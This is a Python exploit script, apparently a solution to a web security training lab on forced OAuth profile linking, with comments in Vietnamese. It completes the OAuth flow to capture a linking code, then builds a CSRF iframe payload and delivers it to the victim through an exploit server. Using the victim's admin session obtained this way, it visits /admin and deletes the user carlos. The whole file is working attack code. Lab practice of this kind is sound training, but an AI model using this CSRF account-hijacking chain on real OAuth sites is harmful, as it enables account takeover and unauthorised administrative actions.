# python oauth2_solution_2.py -t https://0a4700d3044c28e280b058aa00080057.web-security-academy.net/ -u wiener -p peter -es https://exploit-0a720071042e285180f557f601000062.exploit-server.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import urllib.parse
import sys


class OAuth2Exploit:
    def __init__(self, target_url, username, password, exploit_server, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.exploit_server = exploit_server.rstrip('/')

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            
    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\").*(?=\")", html_text)
        if match:
            return match[0]
        return None
    
    def login(self, follow_redirects=False):
        url = f"{self.url}/login"
        
        respone_get_login = self.send_request_get(url=url)
        
        csrf = self.extract_csrf_token(html_text=respone_get_login.text)
        if (not csrf):
            print(f"[!] Failed extract csrf token!")
            sys.exit(1)
            
        print(f"[!] DEBUG csrf token: {csrf}")
        

        
        data = {
            "username": f"{self.username}",
            "password": f"{self.password}",
            "csrf": csrf
        }
        
        respone_login = self.session.post(url=url, data=data, follow_redirects=follow_redirects)
        return respone_login
    
    def logout(self, follow_redirects=False):
        url = f"{self.url}/logout"
        
        respone_logout = self.session.get(url=url, follow_redirects=follow_redirects)
        return respone_logout

    def my_account(self, follow_redirects=False):
        my_account_url = f"{self.url}/my-account"
        response = self.session.get(url=my_account_url, follow_redirects=follow_redirects)
        return response

    def send_request_get(self, url, headers=None, follow_redirects=False):
        response = self.session.get(url=url, headers=headers, follow_redirects=follow_redirects)
        return response

    def send_request_post(self, url, data=None, headers=None, follow_redirects=False):
        response = self.session.post(url=url, data=data, headers=headers, follow_redirects=follow_redirects)
        return response

    def action_payload_exploit_server(self, formAction, payload=None, follow_redirects=False):
        url = self.exploit_server

        data = {
            "urlIsHttps": "on",
            "responseFile": "/exploit",
            "responseHead": "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8",
            "responseBody": payload,
            "formAction": formAction,
        }

        respone = self.session.post(url=url, data=data, follow_redirects=follow_redirects)
        return respone


def main():
    parser = argparse.ArgumentParser(description="Lab: Forced OAuth profile linking")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-es", "--exploit-server", required=True, help="Attacker server URL (e.g. http://exploit-xxx.exploit-server.net/exploit)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = OAuth2Exploit(args.target, args.username, args.password, args.exploit_server, args.proxy)

    # Step 1:
    print("\n[*] Step 1: Login và lấy URL OAuth2 init để thực hiện chức năng liên kết account với social media")
    response_login = exploit_bot.login(follow_redirects=True)
    print(f"[!] DEBUG status code: {response_login.status_code}")
    # print(f"[!] DEBUG text: \n{response_login.text}")
    url_step_1 = re.findall(r"(?<=\<p\>\<a\shref\=\').*(?=\')", response_login.text)
    if (not url_step_1[0]):
        print(f"[!] Failed to get URL OAuth2 init!")
        sys.exit(1)
    print(f"[!] DEBUG URL step 1: {url_step_1[0]}")
    
    oauth_domain = re.findall(r"(?<=https:\/\/).*?(?=\/)", urllib.parse.unquote_plus(url_step_1[0]))
    oauth_url = f"https://{oauth_domain[0]}"
    print(f"[+] OAuth domain: {oauth_domain[0]}")
    
    # Step 2:
    print("\n[*] Step 2: Theo dõi URL authorization để lấy form đăng nhập")
    response_step_2 = exploit_bot.send_request_get(url=url_step_1[0], follow_redirects=True)
    
    endpoint_step_2_login = re.findall(r"(?<=action=\").*?(?=\")", response_step_2.text)
    url_step_2_login = oauth_url + endpoint_step_2_login[0]
    print(f"[+] Endpoint đăng nhập: {url_step_2_login}")

    data_step_2_login = {
        "username": "peter.wiener",
        "password": "hotdog"
    }
    
    # Step 3:
    print("\n[*] Step 3: Gửi thông tin đăng nhập")
    response_step_2 = exploit_bot.send_request_post(url=url_step_2_login, data=data_step_2_login, follow_redirects=True)
    endpoint_step_3_confirm_permission = re.findall(r"(?<=action=\").*?(?=\")", response_step_2.text)
    url_step_3_confirm_permission = oauth_url + endpoint_step_3_confirm_permission[0]
    print(f"[+] Endpoint xác nhận quyền: {url_step_3_confirm_permission}")
    
    # Step 4:
    print("\n[*] Step 4: Xác nhận cấp quyền")
    response_step_3 = exploit_bot.send_request_post(url=url_step_3_confirm_permission, follow_redirects=False)
    location = response_step_3.headers.get("Location")
    print(f"[+] Location header: {location}")
    
    # Step 5:
    print("\n[*] Step 5: Redirect để lấy oauth_linking")
    response_step_4 = exploit_bot.send_request_get(url=location, follow_redirects=False)
    print(f"[+] DEBUG: {response_step_4.text}")
    code = re.findall(r"(?<=code\=).*(?=\.)", response_step_4.text)
    if (not code[0]):
        print(f"[!] Failed to get oauth_linking code!")
        sys.exit(1)
    print(f"[+] DEBUG oauth_linking code: {code[0]}")
    
    # Step 6: Store payload csrf
    print("\n[*] Step 6: Store payload csrf")
    payload_csrf = f'<iframe src="{exploit_bot.url}/oauth-linking?code={code[0]}"></iframe>'
    print(f"[+] DEBUG: {payload_csrf}")
    exploit_bot.action_payload_exploit_server(payload=payload_csrf, formAction="STORE", follow_redirects=True)
    
    # Step 7: Send payload to victim
    print("\n[*] Step 7: Send payload to victim")
    exploit_bot.action_payload_exploit_server(payload=payload_csrf, formAction="DELIVER_TO_VICTIM", follow_redirects=True)
    
    # Step 8: Check log exploit server
    print("\n[*] Step 8: Check log exploit server")
    response_log = exploit_bot.action_payload_exploit_server(payload=payload_csrf, formAction="ACCESS_LOG", follow_redirects=True)
    print(f"[+] DEBUG: {response_log.text}")
    
    # Step 9: Logout account 
    print("\n[*] Step 9: Logout account")
    exploit_bot.logout(follow_redirects=True)
    
    # Step 10: Log in with social media
    print("\n[*] Step 10: Log in with social media")
    response_my_account = exploit_bot.my_account(follow_redirects=True)

    url_step_10 = re.findall(r"(?<=rgb\(77\,\s144\,\s254\)\'\shref\=\').*(?=\'\>)", response_my_account.text)
    if (not url_step_10[0]):
        print(f"[!] Failed to get URL OAuth2 init!")
        sys.exit(1)
    print(f"[!] DEBUG URL: {url_step_10[0]}")
    
    response_step_10 = exploit_bot.send_request_get(url=url_step_10[0], follow_redirects=True)
    # print(f"[+] DEBUG: {response_step_10.text}")
    
    # Step 11: Fetch /admin
    print("\n[*] Step 11: Fetch /admin")
    response_step_11 = exploit_bot.send_request_get(url=f"{exploit_bot.url}/admin", follow_redirects=True)
    # print(f"[+] DEBUG: {response_step_11.text}")
    
    # Step 12: Delete account carlos
    print("\n[*] Step 12: Delete account carlos")
    response_step_12 = exploit_bot.send_request_get(url=f"{exploit_bot.url}/admin/delete?username=carlos", follow_redirects=True)
    # print(f"[+] DEBUG: {response_step_12.text}")
    
    if "Congratulations, you solved the lab!" in response_step_12.text:
        print(f"[*] Solved lab!")
    else:
        print("[-] Exploit chưa thành công, kiểm tra lại.")


if __name__ == "__main__":
    main()